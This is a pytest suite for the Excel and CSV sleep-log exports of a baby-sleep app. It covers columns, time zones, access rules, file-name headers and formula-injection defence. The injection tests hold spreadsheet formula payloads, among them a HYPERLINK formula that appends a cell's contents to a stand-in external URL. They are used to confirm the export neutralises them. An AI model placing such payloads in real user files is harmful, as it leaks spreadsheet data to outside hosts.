"""Excel export of the sleep log."""

import csv
import io
import uuid
from datetime import datetime, time, timedelta

import pytest
from openpyxl import load_workbook

from baby_sleep.models import Baby, EndReason, SleepSession
from baby_sleep.routers.sleep import _attachment_header
from baby_sleep.services.export import ENDED_TEXT
from tests.test_auto_stop import DAY, at, born_months_before


def _add(client, world, start, end, notes=None):
    body = {"start_at": start, "end_at": end, "notes": notes}
    r = client.post(f"/api/babies/{world.baby_id}/sleep", json=body, headers=world.mom)
    assert r.status_code == 201, r.text
    return r.json()["id"]


def _export(client, world, headers):
    return client.get(f"/api/babies/{world.baby_id}/sleep/export.xlsx", headers=headers)


def test_export_contents(client, world):
    # 23:30 UTC = 01:30 next day in Israel (winter, UTC+2): local dates must be used.
    night = _add(
        client, world, "2026-10-31T23:30:00+00:00", "2026-11-01T05:00:00+00:00", "woke once"
    )
    _add(client, world, "2026-11-01T08:00:00+00:00", "2026-11-01T09:30:00+00:00")
    client.post(
        f"/api/babies/{world.baby_id}/comments",
        json={"body": "Great night", "sleep_session_id": night},
        headers=world.consultant,
    )
    client.post(
        f"/api/babies/{world.baby_id}/comments", json={"body": "General"}, headers=world.dad
    )

    r = _export(client, world, world.mom)
    assert r.status_code == 200
    assert r.headers["content-type"].startswith(
        "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
    )
    assert 'filename="Gili-sleep-log-' in r.headers["content-disposition"]

    wb = load_workbook(io.BytesIO(r.content))
    assert wb.sheetnames == ["Sleep log", "Daily totals", "Comments"]

    log = list(wb["Sleep log"].iter_rows(values_only=True))
    assert log[0][:6] == (
        "Sleep day",
        "Night or nap",
        "Fell asleep",
        "Woke up",
        "Duration",
        "Minutes",
    )
    first = log[1]
    # 01:30 local belongs to the night of 31 Oct (the sleep day, #14).
    assert first[0] == datetime(2026, 10, 31) and first[1] == "night"
    assert first[2] == datetime(2026, 11, 1, 1, 30)  # Israel local time, no tz
    assert first[3] == datetime(2026, 11, 1, 7, 0)
    assert first[5] == 330
    assert first[4] == timedelta(minutes=330)  # shown as 5:30 in Excel
    assert first[7] == "woke once" and first[8] == "mom" and first[9] == 1
    assert log[2][0] == datetime(2026, 11, 1) and log[2][1] == "nap"
    assert len(log) == 3

    totals = list(wb["Daily totals"].iter_rows(values_only=True))
    # Per sleep day: the 01:30 night sleep counts for 31 Oct, the nap for 1 Nov.
    assert [(t[0], t[1], t[5]) for t in totals[1:]] == [
        (datetime(2026, 10, 31), 1, 330.0),
        (datetime(2026, 11, 1), 1, 90.0),
    ]

    comments = list(wb["Comments"].iter_rows(values_only=True))
    assert [(c[1], c[3]) for c in comments[1:]] == [
        ("consultant", "Great night"),
        ("dad", "General"),
    ]
    assert comments[2][2] == "general note"


def test_export_ongoing_sleep_and_empty_log(client, world):
    r = _export(client, world, world.mom)
    wb = load_workbook(io.BytesIO(r.content))
    assert wb["Sleep log"].max_row == 1  # headers only
    client.post(f"/api/babies/{world.baby_id}/sleep/start", headers=world.mom)
    wb = load_workbook(io.BytesIO(_export(client, world, world.mom).content))
    row = next(wb["Sleep log"].iter_rows(min_row=2, values_only=True))
    assert row[3] == "still asleep" and row[5] is None


def test_export_access(client, world):
    assert _export(client, world, world.consultant).status_code == 200
    assert _export(client, world, world.stranger).status_code == 404
    assert client.get(f"/api/babies/{world.baby_id}/sleep/export.xlsx").status_code == 401


def test_export_has_where_and_how_columns(client, world):
    """The two tags of #21 are the last columns of the sleep sheet; empty when not said."""
    body = {
        "start_at": "2026-11-01T08:00:00+00:00",
        "end_at": "2026-11-01T09:30:00+00:00",
        "fell_asleep_where": "stroller",
        "fell_asleep_how": "on_their_own",
    }
    r = client.post(f"/api/babies/{world.baby_id}/sleep", json=body, headers=world.mom)
    assert r.status_code == 201, r.text
    _add(client, world, "2026-11-01T12:00:00+00:00", "2026-11-01T13:00:00+00:00")

    wb = load_workbook(io.BytesIO(_export(client, world, world.consultant).content))
    log = list(wb["Sleep log"].iter_rows(values_only=True))
    assert log[0][10:12] == ("Fell asleep where", "Fell asleep how")
    # Existing columns keep their places (Notes is still the 8th).
    assert log[0][7] == "Notes"
    assert log[1][10:12] == ("stroller", "on their own")
    assert log[2][10:12] == (None, None)


def one_sleep_of_each_ending(client, world, db_session_factory) -> None:
    """Four sleeps of a 9-month-old, one per way a sleep ends (#174), oldest first:
    typed in, stopped automatically (a nap left running past its 3 h limit, closed when the
    app is opened), ended with WAKE UP, and one still running."""
    with db_session_factory() as s:
        baby = s.get(Baby, uuid.UUID(world.baby_id))
        assert baby is not None
        baby.birth_date = born_months_before(DAY, 9)
        s.commit()
    base = f"/api/babies/{world.baby_id}/sleep"
    night_before = at(DAY - timedelta(days=1), 19)
    typed = {"start_at": night_before.isoformat(), "end_at": at(DAY, 6, 30).isoformat()}
    assert client.post(base, json=typed, headers=world.mom).status_code == 201
    r = client.post(f"{base}/start", json={"at": at(DAY, 10).isoformat()}, headers=world.mom)
    assert r.status_code == 201, r.text
    client.get(f"{base}/status", headers=world.mom)  # stops the nap at 13:00 (auto_limit)
    r = client.post(f"{base}/start", json={"at": at(DAY, 15).isoformat()}, headers=world.mom)
    assert r.status_code == 201, r.text
    r = client.post(f"{base}/stop", json={"at": at(DAY, 16).isoformat()}, headers=world.mom)
    assert r.status_code == 200, r.text
    assert client.post(f"{base}/start", headers=world.mom).status_code == 201


def test_export_says_how_each_sleep_ended(client, world, db_session_factory):
    """#174: a last column "Ended" (button / automatic / typed), so a guessed end of a
    forgotten sleep isn't read as a real wake-up. "How logged" still says how it started."""
    one_sleep_of_each_ending(client, world, db_session_factory)
    wb = load_workbook(io.BytesIO(_export(client, world, world.consultant).content))
    log = list(wb["Sleep log"].iter_rows(values_only=True))
    assert log[0][-1] == "Ended"
    assert log[0][6] == "How logged" and log[0][10:12] == ("Fell asleep where", "Fell asleep how")
    assert [(row[6], row[-1]) for row in log[1:]] == [
        ("manual", "typed"),
        ("button", "automatic"),  # started with SLEEP, ended by the app at the 3 h limit
        ("button", "button"),
        ("button", None),  # still running: it hasn't ended
    ]
    assert log[2][2:4] == (datetime.combine(DAY, time(10)), datetime.combine(DAY, time(13)))

    # The CSV file has the same column and values; the running sleep's cell is empty.
    rows = _csv_rows(client, world, world.mom)
    assert rows[0][-1] == "Ended"
    assert [r[-1] for r in rows[1:]] == ["typed", "automatic", "button", ""]


def test_every_end_reason_has_a_word_in_the_ended_column():
    """A new way a sleep can end must get its word here, or the download would fail."""
    assert set(ENDED_TEXT) == set(EndReason)


def test_a_finished_sleep_without_a_reason_is_not_shown_as_running(
    client, world, db_session_factory
):
    """Every path of the app saves a reason with the end time, but a row written straight to
    the database might not: its "Ended" says "typed" (the database's own default for a
    finished row), never the empty cell of a running sleep."""
    sid = _add(client, world, "2026-11-01T08:00:00+00:00", "2026-11-01T09:00:00+00:00")
    with db_session_factory() as s:
        row = s.get(SleepSession, uuid.UUID(sid))
        assert row is not None
        row.end_reason = None
        s.commit()
    wb = load_workbook(io.BytesIO(_export(client, world, world.mom).content))
    assert list(wb["Sleep log"].iter_rows(values_only=True))[1][-1] == "typed"
    assert _csv_rows(client, world, world.mom)[1][-1] == "typed"


def test_a_consultants_export_of_an_overdue_open_sleep_says_automatic(
    client, world, db_session_factory
):
    """#176 + #174: a consultant's read never saves the automatic stop, but their file shows
    the overdue sleep as the parents will see it: ended at its limit, "automatic"."""
    with db_session_factory() as s:
        baby = s.get(Baby, uuid.UUID(world.baby_id))
        assert baby is not None
        baby.birth_date = born_months_before(DAY, 9)
        s.commit()
    base = f"/api/babies/{world.baby_id}/sleep"
    r = client.post(f"{base}/start", json={"at": at(DAY, 10).isoformat()}, headers=world.mom)
    assert r.status_code == 201, r.text
    sid = r.json()["id"]

    wb = load_workbook(io.BytesIO(_export(client, world, world.consultant).content))
    last = list(wb["Sleep log"].iter_rows(values_only=True))[-1]
    assert last[3] == datetime.combine(DAY, time(13)) and last[-1] == "automatic"
    assert _csv_rows(client, world, world.consultant)[-1][-1] == "automatic"
    with db_session_factory() as s:  # shown, not saved
        row = s.get(SleepSession, uuid.UUID(sid))
        assert row is not None and row.end_at is None and row.end_reason is None


# ---------- CSV export (#38) and text that looks like a formula (#47) ----------


def _csv_rows(client, world, headers):
    r = client.get(f"/api/babies/{world.baby_id}/sleep/export.csv", headers=headers)
    assert r.status_code == 200, r.text
    assert r.headers["content-type"].startswith("text/csv")
    assert 'filename="Gili-sleep-log-' in r.headers["content-disposition"]
    # A byte order mark, so Excel opens Hebrew notes as UTF-8.
    assert r.content.startswith(b"\xef\xbb\xbf")
    return list(csv.reader(io.StringIO(r.content.decode("utf-8-sig"))))


def test_csv_export_has_the_sleep_log_sheet(client, world):
    """The same columns and rows as the Excel "Sleep log" sheet, as plain text."""
    night = _add(
        client, world, "2026-10-31T23:30:00+00:00", "2026-11-01T05:00:00+00:00", "woke once"
    )
    client.post(
        f"/api/babies/{world.baby_id}/comments",
        json={"body": "Great night", "sleep_session_id": night},
        headers=world.consultant,
    )
    body = {
        "start_at": "2026-11-01T08:00:00+00:00",
        "end_at": "2026-11-01T09:30:20+00:00",
        "fell_asleep_where": "stroller",
        "fell_asleep_how": "on_their_own",
        "notes": "שינה בעגלה",
    }
    r = client.post(f"/api/babies/{world.baby_id}/sleep", json=body, headers=world.mom)
    assert r.status_code == 201, r.text
    client.post(f"/api/babies/{world.baby_id}/sleep/start", headers=world.mom)

    rows = _csv_rows(client, world, world.consultant)
    wb = load_workbook(io.BytesIO(_export(client, world, world.mom).content))
    assert tuple(rows[0]) == next(wb["Sleep log"].iter_rows(values_only=True))
    assert rows[1] == [
        "2026-10-31",
        "night",
        "2026-11-01 01:30",
        "2026-11-01 07:00",
        "5:30",
        "330",
        "manual",
        "woke once",
        "mom",
        "1",
        "",
        "",
        "typed",
    ]
    nap = rows[2]
    assert nap[3:6] == ["2026-11-01 11:30", "1:30", "90.3"]  # seconds kept in the minutes
    assert nap[7] == "שינה בעגלה" and nap[10:12] == ["stroller", "on their own"]
    running = rows[3]
    assert running[3] == "still asleep" and running[4:6] == ["", ""] and running[6] == "button"
    assert running[-1] == ""  # "Ended": not yet
    assert len(rows) == 4


def test_csv_export_access(client, world):
    url = f"/api/babies/{world.baby_id}/sleep/export.csv"
    assert client.get(url, headers=world.consultant).status_code == 200
    assert client.get(url, headers=world.stranger).status_code == 404
    assert client.get(url).status_code == 401


FORMULA_TEXTS = ["=1+1", "+972 50", "-5 min", "@SUM(A1)", "\t=1", "\r=1"]


def test_csv_export_never_starts_a_cell_with_a_formula(client, world):
    """Text typed by members can't become a live formula when the CSV is opened in a
    spreadsheet: a leading = + - @ (or tab / carriage return) gets an apostrophe."""
    for i, text in enumerate(FORMULA_TEXTS):
        _add(
            client,
            world,
            f"2026-11-0{i + 1}T08:00:00+00:00",
            f"2026-11-0{i + 1}T09:00:00+00:00",
            text,
        )
    rows = _csv_rows(client, world, world.mom)
    assert [r[7] for r in rows[1:]] == ["'" + t for t in FORMULA_TEXTS]


def test_export_never_writes_formulas(client, world):
    """#47: notes, comments and names reach Excel as text, never as formulas."""
    _add(client, world, "2026-11-01T08:00:00+00:00", "2026-11-01T09:00:00+00:00", "=1+1")
    client.post(
        f"/api/babies/{world.baby_id}/comments",
        json={"body": '=HYPERLINK("https://example.invalid/?d="&B2,"Open notes")'},
        headers=world.consultant,
    )
    r = client.patch("/api/me", json={"display_name": "=2*21"}, headers=world.dad)
    assert r.status_code == 200, r.text
    client.post(f"/api/babies/{world.baby_id}/comments", json={"body": "hi"}, headers=world.dad)

    wb = load_workbook(io.BytesIO(_export(client, world, world.mom).content))
    formulas = [
        (ws.title, c.coordinate)
        for ws in wb
        for row in ws.iter_rows()
        for c in row
        if c.data_type == "f"
    ]
    assert formulas == []
    # Shown exactly as typed.
    assert wb["Sleep log"]["H2"].value == "=1+1"
    comments = list(wb["Comments"].iter_rows(values_only=True))
    assert comments[1][3].startswith("=HYPERLINK(")
    assert comments[2][1] == "=2*21"


def _rename_baby(factory, baby_id: str, name: str) -> None:
    """Give the shared test baby another (synthetic) name, straight in the database."""
    with factory() as db:
        baby = db.get(Baby, uuid.UUID(baby_id))
        assert baby is not None
        baby.name = name
        db.commit()


# A name outside Latin-1 (Hebrew) can't go raw in an HTTP header: both exports returned 500 (#61).
# Expected: (name, the ASCII fallback in filename="…", the start of the real name in filename*).
EXPORT_NAMES = [
    ("נועה", 'filename="sleep-log-', "filename*=UTF-8''%D7%A0%D7%95%D7%A2%D7%94-sleep-log-"),
    ("Noa נועה 🌙", 'filename="Noa-sleep-log-', "filename*=UTF-8''Noa-%D7%A0%D7%95%D7%A2%D7%94-"),
    ("🌙✨", 'filename="baby-sleep-log-', None),  # no letters at all: "baby", as before
    ("Zoë", 'filename="Zoe-sleep-log-', "filename*=UTF-8''Zo%C3%AB-sleep-log-"),
    ("Mia", 'filename="Mia-sleep-log-', None),  # plain ASCII: the header is unchanged
]


@pytest.mark.parametrize("extension", ["xlsx", "csv"])
@pytest.mark.parametrize(("name", "fallback", "utf8_name"), EXPORT_NAMES)
def test_export_file_name_for_any_baby_name(
    client, world, db_session_factory, extension, name, fallback, utf8_name
):
    _rename_baby(db_session_factory, world.baby_id, name)
    url = f"/api/babies/{world.baby_id}/sleep/export.{extension}"
    for who in (world.mom, world.consultant):
        r = client.get(url, headers=who)
        assert r.status_code == 200, r.text
        header = r.headers["content-disposition"]
        assert header.startswith("attachment; ")
        assert fallback in header and header.isascii()
        if utf8_name is None:
            assert "filename*=" not in header
        else:
            assert utf8_name in header and header.endswith(f".{extension}")


def test_attachment_header_spells_out_both_names():
    """The exact header (#61): an ASCII copy first, then the real name per RFC 5987."""
    assert _attachment_header("Mia-sleep-log-2026-12-06.csv") == (
        'attachment; filename="Mia-sleep-log-2026-12-06.csv"'
    )
    assert _attachment_header("נועה-sleep-log-2026-12-06.xlsx") == (
        'attachment; filename="sleep-log-2026-12-06.xlsx"; '
        "filename*=UTF-8''%D7%A0%D7%95%D7%A2%D7%94-sleep-log-2026-12-06.xlsx"
    )
